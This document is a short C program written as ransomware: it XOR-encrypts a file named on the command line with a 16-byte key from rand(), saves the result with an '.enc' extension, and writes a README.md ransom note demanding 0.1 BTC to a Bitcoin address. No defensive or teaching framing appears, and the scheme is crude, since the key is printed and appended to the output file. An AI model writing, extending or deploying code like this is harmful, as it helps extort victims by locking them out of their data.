#include <stdio.h> 
#include <stdlib.h> 
#include <stdint.h>
#include <time.h>
#include <string.h>

void generate_random_key(uint8_t* key, size_t key_size) {
    for (size_t i = 0; i < key_size; i++) {
        key[i] = rand() % 256;
    }
}

void encrypt_file(char *filename, uint8_t* key, size_t key_size) {
    FILE *file = fopen(filename, "r");
    if (file == NULL) {
        return;
    }

    fseek(file, 0, SEEK_END);
    long file_size = ftell(file);
    fseek(file, 0, SEEK_SET);

    char *buffer = malloc(file_size);
    fread(buffer, 1, file_size, file);
    fclose(file);

    for (long i = 0; i < file_size; i++) {
        buffer[i] ^= key[i % key_size];
    }

    // new file name
    char *new_filename = malloc(strlen(filename) + 5);

    strcpy(new_filename, filename);
    strcat(new_filename, ".enc");

    file = fopen(new_filename, "w");
    fwrite(buffer, 1, file_size, file);
    fwrite(key, 1, key_size, file);
    fclose(file);

    free(buffer);
}

int main(int argc, char **argv) {
    if (argc != 2) {
        printf("Usage: %s <filename>\n", argv[0]);
        return 1;
    }
    
    srand(time(NULL));

    size_t key_size = 16;
    uint8_t key[key_size];

    generate_random_key(key, key_size);

    printf("Generated key: ");
    for (size_t i = 0; i < key_size; i++) {
        printf("%02x", key[i]);
    }

    encrypt_file(argv[1], key, key_size);

    // Create a ransom note
    FILE *readme = fopen("README.md", "w");
    fprintf(readme, "Your files have been encrypted.\n");
    fprintf(readme, "Please send 0.1 BTC to 1Jz9Av... to get your files back.\n");
    fclose(readme);

    return 0;
}
